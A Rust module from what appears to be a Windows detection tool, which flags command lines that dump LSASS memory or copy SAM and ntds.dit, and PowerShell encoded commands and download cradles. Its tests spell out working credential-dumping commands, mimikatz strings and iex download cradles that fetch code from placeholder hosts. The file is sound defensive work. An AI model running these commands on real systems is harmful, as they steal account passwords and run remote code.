//! What a command line says on Windows: that it copies the stored passwords,
//! and the many ways to have PowerShell run what should not be seen. Pure
//! text, so it is the same on every system.

use crate::detect::procs::{norm_name, open_place};
use crate::util::basename;

/// A command line longer than what is kept of it ends like this
/// (`util::clip`).
const CUT: &str = "...";

/// The words of a command, without quotes and what `cmd` and PowerShell skip.
fn plain_words(cmdline: &str) -> Vec<String> {
    let c: String = cmdline
        .chars()
        .filter(|c| !matches!(c, '"' | '\'' | '^' | '`'))
        .collect();
    c.split(|c: char| c.is_whitespace() || ",;()|&<>{}".contains(c))
        .filter(|w| !w.is_empty())
        .map(str::to_string)
        .collect()
}

/// The words as the program is given them: white space in double quotes does
/// not end one.
fn words(cmdline: &str) -> Vec<String> {
    let (mut out, mut word) = (Vec::new(), String::new());
    let (mut quoted, mut any) = (false, false);
    for c in cmdline.chars() {
        match c {
            '"' => (quoted, any) = (!quoted, true),
            c if c.is_whitespace() && !quoted => {
                if std::mem::take(&mut any) {
                    out.push(std::mem::take(&mut word));
                }
            }
            c => {
                word.push(c);
                any = true;
            }
        }
    }
    if any {
        out.push(word);
    }
    out
}

// --------------------------------------------------- copies of passwords

/// Whose passwords a command copies.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Stolen {
    Lsass,
    Sam,
    Domain,
}

impl Stolen {
    pub fn what(self) -> &'static str {
        match self {
            Stolen::Lsass => "memory of LSASS",
            Stolen::Sam => "the local accounts (SAM)",
            Stolen::Domain => "the domain's accounts (ntds.dit)",
        }
    }

    pub fn meaning(self) -> &'static str {
        match self {
            Stolen::Lsass => "The memory of LSASS holds the passwords or keys of everybody who is signed in to this machine.",
            Stolen::Sam => "The copy holds the password hashes of the local accounts, which can be used without cracking them.",
            Stolen::Domain => "The copy holds the password hashes of every account of the domain.",
        }
    }
}

/// Does this command copy the memory of LSASS, the SAM or the domain's
/// database, and how? `lsass`: its process id, if known.
pub fn dumps(name: &str, cmdline: &str, lsass: Option<u32>) -> Option<(Stolen, &'static str)> {
    let words: Vec<String> = plain_words(cmdline)
        .iter()
        .map(|w| w.to_ascii_lowercase())
        .collect();
    let is = |w: &str, all: &[&str]| all.contains(&w);
    let any = |all: &[&str]| words.iter().any(|w| is(w, all));
    let holds = |s: &str| words.iter().any(|w| w.contains(s));
    // `-ma` and `/ma` are the same.
    let option = |all: &[&str]| {
        let mut o = words.iter().filter_map(|w| w.strip_prefix(['-', '/']));
        o.any(|w| is(w, all))
    };
    let runs =
        |all: &[&str]| is(name, all) || words.iter().any(|w| is(&norm_name(basename(w)), all));
    let lsass_pid = || lsass.is_some_and(|pid| words.iter().any(|w| w.parse() == Ok(pid)));

    if holds("sekurlsa::") || holds("lsadump::") {
        return Some((Stolen::Lsass, "takes passwords out of LSASS (mimikatz)"));
    }
    if holds("comsvcs") {
        let at = words
            .iter()
            .position(|w| w.contains("minidump") || is_24(w));
        // Which process, if a number says it: one of a web application is
        // written out like this too. (Windows reads "624x" as 624.)
        let other = |w: &String| {
            lsass.is_some_and(|pid| w.parse::<u32>().is_ok_and(|n| n != pid)) && !holds("lsass")
        };
        if at.is_some_and(|i| !words.get(i + 1).is_some_and(other)) {
            return Some((
                Stolen::Lsass,
                "writes out the memory of a process with a library of Windows (comsvcs.dll)",
            ));
        }
    }
    let named = any(&["lsass", "lsass.exe"]) || lsass_pid();
    let writer =
        option(&["fullmemdmp"]) || runs(&["sqldumper", "createdump", "tttracer", "rdrleakdiag"]);
    if named && option(&["ma", "mm", "mp", "mk"]) || writer && lsass_pid() {
        return Some((Stolen::Lsass, "writes the memory of LSASS to a file"));
    }
    let packed = [".dmp", ".zip", ".rar", ".7z"];
    if words
        .iter()
        .any(|w| w.contains("lsass") && packed.iter().any(|e| w.ends_with(e)))
    {
        return Some((Stolen::Lsass, "names a file with the memory of LSASS"));
    }
    if words
        .windows(2)
        .any(|w| is(&w[0], &["save", "export"]) && accounts_key(&w[1]))
    {
        return Some((Stolen::Sam, "saves that part of the registry"));
    }
    if runs(&["ntdsutil"]) && any(&["ifm"]) {
        return Some((Stolen::Domain, "makes a copy of the domain's database"));
    }
    let copies = any(&[
        "copy",
        "cp",
        "cpi",
        "copy-item",
        "move",
        "mv",
        "mi",
        "move-item",
        "type",
        "gc",
        "cat",
        "get-content",
        "compress-archive",
    ]) || holds("::copy")
        || runs(&[
            "xcopy", "robocopy", "7z", "7za", "7zr", "rar", "winrar", "tar",
        ])
        || runs(&["esentutl"]) && option(&["y", "vss"])
        || holds("readallbytes")
        || holds("ntdsdump");
    let whose = words.iter().find_map(|w| kept_in(w)).filter(|_| copies)?;
    Some((whose, "copies the file with them"))
}

/// Is this the path of a file in which Windows keeps passwords? (An
/// application may have a folder `config\security` too.)
fn kept_in(path: &str) -> Option<Stolen> {
    let mut parts = Vec::new();
    for part in path.split(['\\', '/']) {
        match part {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            part => parts.push(part),
        }
    }
    match parts[..] {
        [_, .., "ntds.dit"] => Some(Stolen::Domain),
        [.., "system32" | "sysnative", "config", "sam" | "security"]
        | [.., "regback" | "repair", "sam" | "security"] => Some(Stolen::Sam),
        _ => None,
    }
}

/// `#24`, `#+0024`, `#65560`: MiniDump by its number, of which Windows takes
/// the lower 16 bits.
fn is_24(word: &str) -> bool {
    let number = word
        .rsplit_once('#')
        .map(|(_, n)| n.trim_start_matches('+'));
    number.is_some_and(|n| n.parse::<u32>().is_ok_and(|n| n & 0xffff == 24))
}

/// `hklm\sam`, `\\host\HKEY_LOCAL_MACHINE\security\...`
fn accounts_key(word: &str) -> bool {
    let key = match word.strip_prefix("\\\\") {
        Some(w) => w.split_once('\\').map_or("", |(_, k)| k),
        None => word,
    };
    let mut parts = key.split('\\');
    matches!(parts.next(), Some("hklm" | "hkey_local_machine"))
        && matches!(parts.next(), Some("sam" | "security"))
}

// ------------------------------------------------------------ PowerShell

#[derive(Clone, Copy, PartialEq)]
enum Switch {
    /// The next word is encoded code.
    Code,
    /// The next word belongs to it.
    Value,
    /// What follows is for the script or the command.
    Last,
    Alone,
}

/// PowerShell's switches that matter here: the whole word, and how much of it
/// is enough.
const SWITCHES: &[(&str, &str, Switch)] = &[
    ("encodedcommand", "e", Switch::Code),
    ("ec", "ec", Switch::Code),
    ("encodedarguments", "encodeda", Switch::Value),
    ("ea", "ea", Switch::Value),
    ("executionpolicy", "ex", Switch::Value),
    ("ep", "ep", Switch::Value),
    ("windowstyle", "w", Switch::Value),
    ("outputformat", "o", Switch::Value),
    ("of", "of", Switch::Value),
    ("inputformat", "inp", Switch::Value),
    ("if", "if", Switch::Value),
    ("configurationname", "config", Switch::Value),
    ("configurationfile", "configurationf", Switch::Value),
    ("custompipename", "cus", Switch::Value),
    ("settingsfile", "settings", Switch::Value),
    ("workingdirectory", "wo", Switch::Value),
    ("wd", "wd", Switch::Value),
    ("version", "v", Switch::Value),
    ("psconsolefile", "p", Switch::Value),
    ("command", "c", Switch::Last),
    ("commandwithargs", "commandw", Switch::Last),
    ("cwa", "cwa", Switch::Last),
    ("file", "f", Switch::Last),
];

fn switch(word: &str) -> Option<Switch> {
    let first = word.chars().next()?;
    let rest = &word[first.len_utf8()..];
    let rest = match first {
        '-' | '\u{2013}' | '\u{2014}' | '\u{2015}' => rest.strip_prefix(first).unwrap_or(rest),
        // (Not the path of a script.)
        '/' if rest.chars().all(char::is_alphabetic) => rest,
        _ => return None,
    };
    let s = rest.to_lowercase();
    let is =
        |(whole, least, _): &&(&str, &str, Switch)| whole.starts_with(&s) && s.starts_with(least);
    Some(SWITCHES.iter().find(is).map_or(Switch::Alone, |s| s.2))
}

/// The code in `powershell -enc <code>`, however the switch is written. It
/// goes by PowerShell's own rules, so `-Encoding` is something else.
pub fn encoded(cmdline: &str) -> Option<String> {
    let words = words(cmdline);
    // The first word is the program. A path with spaces and no quotes around
    // it is several.
    let program = |w: &String| matches!(&*norm_name(basename(w)), "powershell" | "pwsh");
    let later = words.iter().take(4).position(program).filter(|i| *i > 0);
    [Some(0), later]
        .into_iter()
        .flatten()
        .find_map(|program| encoded_in(words.get(program + 1..)?))
}

/// Is this all it does: show a page in the browser? Tools made with Node.js do
/// so in this way. Within quotes only `$` and a backtick do something, and no
/// quote of any kind is left in there.
pub fn opens_a_page(code: &str) -> bool {
    let Some((verb, rest)) = code.trim().split_once(' ') else {
        return false;
    };
    let quoted = ['"', '\'']
        .iter()
        .find_map(|q| rest.trim().strip_prefix(*q)?.strip_suffix(*q));
    let address = quoted.unwrap_or("").to_ascii_lowercase();
    let starts = ["start", "start-process", "saps"];
    starts.contains(&verb.to_ascii_lowercase().as_str())
        && (address.starts_with("http://") || address.starts_with("https://"))
        && (address.bytes()).all(|b| b.is_ascii_graphic() && !b"\"'`$".contains(&b))
}

fn encoded_in(words: &[String]) -> Option<String> {
    let mut words = words.iter();
    while let Some(w) = words.next() {
        match switch(w)? {
            Switch::Code => return utf16_in_base64(words.next()?),
            Switch::Value => {
                words.next();
            }
            Switch::Last => return None,
            Switch::Alone => {}
        }
    }
    None
}

/// What PowerShell would refuse to decode is no code.
fn utf16_in_base64(code: &str) -> Option<String> {
    let cut = code.ends_with(CUT);
    let code: Vec<u8> = code
        .trim_end_matches(CUT)
        .bytes()
        .filter(|b| !b.is_ascii_whitespace())
        .collect();
    let digits = code.iter().position(|b| *b == b'=').unwrap_or(code.len());
    let (digits, end) = code.split_at(digits);
    let padded = end.len() <= 2 && end.iter().all(|b| *b == b'=') && code.len().is_multiple_of(4);
    if !cut && !padded {
        return None;
    }
    let (mut bits, mut n) = (0u32, 0);
    let mut bytes = Vec::with_capacity(digits.len());
    for d in digits {
        let v = match d {
            b'A'..=b'Z' => d - b'A',
            b'a'..=b'z' => d - b'a' + 26,
            b'0'..=b'9' => d - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => return None,
        };
        (bits, n) = (bits << 6 | u32::from(v), n + 6);
        if n >= 8 {
            n -= 8;
            bytes.push((bits >> n) as u8);
        }
    }
    if bytes.len() < 4 || !cut && !bytes.len().is_multiple_of(2) {
        return None;
    }
    let text: Vec<u16> = bytes
        .as_chunks()
        .0
        .iter()
        .map(|b| u16::from_le_bytes(*b))
        .collect();
    Some(String::from_utf16_lossy(&text))
}

/// What fetches something, and hands it to what runs it, in one command.
pub fn cradle(cmdline: &str) -> bool {
    const FETCH: &[&str] = &[
        "iwr",
        "irm",
        "curl",
        "curl.exe",
        "wget",
        "invoke-webrequest",
        "invoke-restmethod",
        "start-bitstransfer",
    ];
    let c: String = cmdline
        .chars()
        .filter(|c| !matches!(c, '`' | '^'))
        .collect();
    let c = c.to_ascii_lowercase();
    let mut runs = c.contains("[scriptblock]::create");
    let mut fetches = false;
    for w in c.split(|c: char| !(c.is_ascii_alphanumeric() || ".-_".contains(c))) {
        runs |= matches!(w, "iex" | "invoke-expression");
        fetches |= FETCH.contains(&w)
            || [".downloadstring", ".downloaddata", ".openread"]
                .iter()
                .any(|e| w.ends_with(e));
    }
    runs && fetches
}

/// A script (or, in a folder where everybody can put files, a program) that
/// curl or PowerShell was told to save: the file, and the host it is from.
pub fn fetched(name: &str, cmdline: &str) -> Option<(String, String)> {
    let shell = matches!(name, "powershell" | "pwsh");
    if !shell && name != "curl" {
        return None;
    }
    let words = if shell {
        plain_words(cmdline)
    } else {
        words(cmdline)
    };
    let address = words.iter().find(|w| {
        w.split_once("://").is_some_and(|(s, _)| {
            ["http", "https", "ftp"]
                .iter()
                .any(|k| s.eq_ignore_ascii_case(k))
        })
    })?;
    let mut file = None;
    let mut it = words.iter().skip(1);
    while let Some(w) = it.next() {
        let l = w.to_ascii_lowercase();
        // (PowerShell takes the beginning of a switch for the whole.)
        let to = |whole: &str| l.len() >= 5 && whole.starts_with(&l);
        let after = if shell {
            (to("-outfile") || to("-destination")).then(|| it.next())
        } else if l == "--output" {
            Some(it.next())
        } else if l == "--remote-name" {
            Some(None)
        } else if w.starts_with('-') && !w.starts_with("--") {
            // (-sSLo x.ps1, -ox.ps1, -LO)
            match w.find(['o', 'O']) {
                Some(i) if w[i..].starts_with('O') => Some(None),
                Some(i) if i + 1 < w.len() => {
                    file = Some(w[i + 1..].to_string());
                    break;
                }
                Some(_) => Some(it.next()),
                None => None,
            }
        } else {
            None
        };
        if let Some(after) = after {
            // (By its own name: the last part of the address.)
            let own = || {
                let path = address.split(['?', '#']).next().unwrap_or("");
                basename(path).to_string()
            };
            file = Some(after.cloned().unwrap_or_else(own));
            break;
        }
    }
    let file = file?;
    let end = file.rsplit_once('.')?.1.to_ascii_lowercase();
    let script = ["ps1", "psm1", "bat", "cmd", "vbs", "vbe", "hta", "wsf"];
    let program = ["exe", "dll", "scr", "js", "jse"];
    let open = open_place(&file)
        || file
            .get(1..)
            .is_some_and(|f| f.to_ascii_lowercase().starts_with(":\\programdata\\"));
    if !script.contains(&&*end) && !(open && program.contains(&&*end)) {
        return None;
    }
    let host = address.split_once("://").map_or("", |(_, h)| h);
    let host = host.split(['/', '?', '#']).next().unwrap_or("");
    let host = host.rsplit('@').next().unwrap_or(host).to_ascii_lowercase();
    Some((file, host))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// As PowerShell wants it.
    pub fn code(text: &str) -> String {
        const DIGITS: &[u8; 64] =
            b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let bytes: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
        let mut out = String::new();
        for c in bytes.chunks(3) {
            let b = [c[0], *c.get(1).unwrap_or(&0), *c.get(2).unwrap_or(&0)];
            let n = u32::from(b[0]) << 16 | u32::from(b[1]) << 8 | u32::from(b[2]);
            for i in 0..4 {
                match i <= c.len() {
                    true => out.push(DIGITS[(n >> (18 - 6 * i)) as usize & 63] as char),
                    false => out.push('='),
                }
            }
        }
        out
    }

    #[test]
    fn copies_of_passwords() {
        use Stolen::*;
        for (name, cmd, what) in [
            (
                "rundll32",
                r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Windows\Temp\a.bin full",
                Lsass,
            ),
            (
                "rundll32",
                r"rundll32 comsvcs.dll,#24 624 a.bin full",
                Lsass,
            ),
            (
                "x",
                r"x.exe C:\windows\system32\comsvcs.dll #+00024 624x 5 full",
                Lsass,
            ),
            ("rundll32", "rundll32 comsvcs.dll #65560 624 a full", Lsass),
            (
                "powershell",
                r#"powershell -c "rundll32 comsvcs.dll, MiniDump (Get-Process lsass).Id a.bin full""#,
                Lsass,
            ),
            (
                "procdump64",
                "procdump64.exe -accepteula -ma lsass.exe a.dmp",
                Lsass,
            ),
            ("y", "y.exe /accepteula /mm 624 z", Lsass),
            (
                "rdrleakdiag",
                r"rdrleakdiag.exe /p 624 /o C:\x /fullmemdmp /wait 1",
                Lsass,
            ),
            ("createdump", "createdump.exe -u -f a.bin 624", Lsass),
            ("7z", r"7z a C:\x\lsass.zip C:\x\a", Lsass),
            (
                "m",
                r#"m.exe "privilege::debug" "sekurlsa::logonpasswords""#,
                Lsass,
            ),
            ("reg", r"reg save HKLM\SAM C:\x\s", Sam),
            ("reg", r#"reg.exe  save "hklm\security" x /y"#, Sam),
            ("cmd", r"cmd.exe /c r^eg save HKEY_LOCAL_MACHINE\SAM x", Sam),
            (
                "reg",
                r"reg export \\db.example.com\HKLM\SECURITY\Policy x",
                Sam,
            ),
            (
                "cmd",
                r"cmd /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM x",
                Sam,
            ),
            (
                "ntdsutil",
                r#"ntdsutil "ac i ntds" "ifm" "create full C:\x" q q"#,
                Domain,
            ),
            (
                "esentutl",
                r"esentutl.exe /y /vss C:\Windows\NTDS\ntds.dit /d x",
                Domain,
            ),
            (
                "cmd",
                r"cmd /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\NTDS.dit x",
                Domain,
            ),
            (
                "powershell",
                r"powershell [IO.File]::ReadAllBytes('C:\Windows\NTDS\ntds.dit')",
                Domain,
            ),
            (
                "powershell",
                r"powershell [IO.File]::Copy('C:/Windows/NTDS/ntds.dit','x')",
                Domain,
            ),
            (
                "powershell",
                r"powershell cpi E:/Windows//System32\.\config/x/../SAM x",
                Sam,
            ),
            (
                "cmd",
                r"cmd /c type E:\Windows\System32\config\RegBack\SECURITY > x",
                Sam,
            ),
        ] {
            let found = dumps(name, cmd, Some(624)).map(|d| d.0);
            assert_eq!(found, Some(what), "{}", cmd);
        }
    }

    #[test]
    fn what_backups_and_support_do_is_no_copy_of_passwords() {
        for (name, cmd) in [
            ("esentutl", r"esentutl /g C:\Windows\NTDS\ntds.dit"),
            ("esentutl", r"esentutl /mh C:\Windows\NTDS\ntds.dit"),
            (
                "ntdsutil",
                r#"ntdsutil "activate instance ntds" files integrity q q"#,
            ),
            ("cmd", r"cmd /c dir C:\Windows\NTDS\ntds.dit"),
            (
                "powershell",
                r"powershell Get-Item C:\Windows\NTDS\ntds.dit",
            ),
            ("reg", r"reg save hklm\software D:\b\software"),
            ("reg", r"reg save hklm\system D:\b\system"),
            ("reg", r"reg query hklm\sam"),
            ("reg", r"reg export hklm\software\sam x"),
            ("procdump", "procdump -ma w3wp.exe"),
            ("procdump", "procdump -ma 4711"),
            ("rundll32", "rundll32 comsvcs.dll, MiniDump 4711 a.dmp full"),
            ("werfault", "WerFault.exe -u -p 624 -s 100"),
            (
                "wbadmin",
                "wbadmin start systemstatebackup -backupTarget:D:",
            ),
            ("mysqldump", "mysqldump --port 624 shop"),
            ("robocopy", r"robocopy C:\config D:\config sample.txt"),
            (
                "robocopy",
                r"robocopy D:\app\config\security E:\b\config\security /MIR",
            ),
            ("cmd", r"cmd /c copy C:\project\config\sam D:\b"),
        ] {
            assert_eq!(dumps(name, cmd, Some(624)), None, "{}", cmd);
        }
        assert_eq!(dumps("x", "x -ma 624", None), None, "LSASS is not known");
        assert!(dumps("rundll32", "rundll32 comsvcs.dll MiniDump 624 a full", None).is_some());
    }

    #[test]
    fn encoded_commands_however_they_are_written() {
        let c = code("Get-Date");
        for cmd in [
            format!("powershell -e {c}"),
            format!("powershell.exe -nop -w hidden -ep bypass -ec {c}"),
            format!("powershell -en {c}"),
            format!("powershell -NoProfile -ENCODEDCOMMAND {c}"),
            format!("powershell /enc {c}"),
            format!("powershell --enc {c}"),
            format!("powershell \u{2013}enc {c}"),
            format!("powershell -enc \"{} {}\"", &c[..4], &c[4..]),
            format!(r"C:\Program Files\PowerShell\7\pwsh.exe -e {c}"),
            format!("\"C:\\Program Files\\PowerShell\\7\\pwsh.exe\" -e {c}"),
            // Whoever starts it chooses the first word.
            format!("x -e {c} pwsh"),
        ] {
            assert_eq!(encoded(&cmd).as_deref(), Some("Get-Date"), "{}", cmd);
        }
        // Only the beginning was kept.
        let long = crate::util::clip(
            &format!("powershell -e {}", code(&"Get-Date;".repeat(900))),
            4096,
        );
        assert!(encoded(&long).is_some_and(|t| t.starts_with("Get-Date;Get-Date")));
        for cmd in [
            "powershell Get-Content x -Encoding UTF8",
            "powershell -ExecutionPolicy Bypass -File a.ps1",
            "powershell -ep RemoteSigned",
            "powershell -File deploy.ps1 -E ProductionEnvironment",
            "powershell deploy.ps1 -E Stagings",
            "pwsh /opt/deploy.ps1 -E Stagings",
            "powershell -e",
            "powershell -e not-base64",
            "powershell -e QQ==",
            "powershell",
            "",
        ] {
            assert_eq!(encoded(cmd), None, "{}", cmd);
        }
    }

    #[test]
    fn what_only_opens_a_page() {
        for code in [
            "Start \"http://localhost:5173/\"",
            "start-process 'https://auth.example.com/login?state=a;b&c=(d)'",
        ] {
            assert!(opens_a_page(code), "{}", code);
        }
        for code in [
            "Start \"http://192.0.2.1/$(iex x)\"",
            "Start \"http://192.0.2.1/`\"; iex x\"",
            "Start \"http://192.0.2.1/\"; iex \"x\"",
            "Start \"http://192.0.2.1/\u{201d}; iex x #\"",
            "Start \"http://192.0.2.1/\" -Wait",
            "Start \"calc.exe\"",
            "Start http://192.0.2.1/",
            "iex \"http://192.0.2.1/\"",
            "Start \"",
            "Start",
        ] {
            assert!(!opens_a_page(code), "{}", code);
        }
    }

    #[test]
    fn fetched_and_run_at_once() {
        for cmd in [
            "powershell -c iex (iwr http://203.0.113.5/a)",
            "powershell -c \"irm https://example.com/install.ps1 | iex\"",
            "powershell i`rm https://example.com/a | i`ex",
            "powershell Invoke-Expression (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')",
            "powershell &([ScriptBlock]::Create((curl http://203.0.113.5/a)))",
        ] {
            assert!(cradle(cmd), "{}", cmd);
        }
        for cmd in [
            "powershell irm https://example.com/status",
            "powershell Invoke-WebRequest https://example.com/s.zip -OutFile setup.zip",
            "powershell Get-Irma | complex.ps1",
            "powershell iex $x",
        ] {
            assert!(!cradle(cmd), "{}", cmd);
        }
    }

    #[test]
    fn saved_scripts() {
        let of = |name: &str, cmd: &str| fetched(name, cmd);
        for (name, cmd, file) in [
            ("curl", "curl -o x.ps1 https://example.com/x", "x.ps1"),
            (
                "curl",
                "curl.exe -sSLo x.bat https://example.com/x",
                "x.bat",
            ),
            ("curl", "curl https://example.com/x/y.ps1?a=1 -O", "y.ps1"),
            (
                "curl",
                r"curl https://example.com/x -o C:\Users\Public\a.exe",
                r"C:\Users\Public\a.exe",
            ),
            (
                "curl",
                r"curl https://example.com/x --output C:\ProgramData\a.dll",
                r"C:\ProgramData\a.dll",
            ),
            (
                "powershell",
                r"powershell iwr https://example.com/x -OutFile 'C:\x\a.ps1'",
                r"C:\x\a.ps1",
            ),
            (
                "powershell",
                "powershell iwr https://example.com/x -OutFi a.ps1",
                "a.ps1",
            ),
        ] {
            let found = of(name, cmd);
            assert_eq!(found, Some((file.into(), "example.com".into())), "{}", cmd);
        }
        for (name, cmd) in [
            ("curl", "curl -o node.zip https://example.com/node.zip"),
            ("curl", "curl -o setup.msi https://example.com/setup.msi"),
            ("curl", r"curl -o C:\tools\a.exe https://example.com/a.exe"),
            ("curl", "curl https://example.com/a.ps1"),
            ("curl", "curl -o"),
            ("powershell", "powershell Get-Content a.ps1"),
            ("notepad", "notepad -o x.ps1 https://example.com/x"),
        ] {
            assert_eq!(of(name, cmd), None, "{}", cmd);
        }
    }

    #[test]
    fn anything_can_be_read() {
        for text in [
            "\u{2013}", "-", "/", "\"", "\"\"", "- - -", "-o\u{e9}", "# #", "\\\\", "\\\\x", "...",
        ] {
            for name in ["powershell", "curl", "reg"] {
                let cmd = format!("{} {} {} https://", name, text, text);
                encoded(&cmd);
                cradle(&cmd);
                fetched(name, &cmd);
                dumps(name, &cmd, Some(1));
            }
        }
    }
}
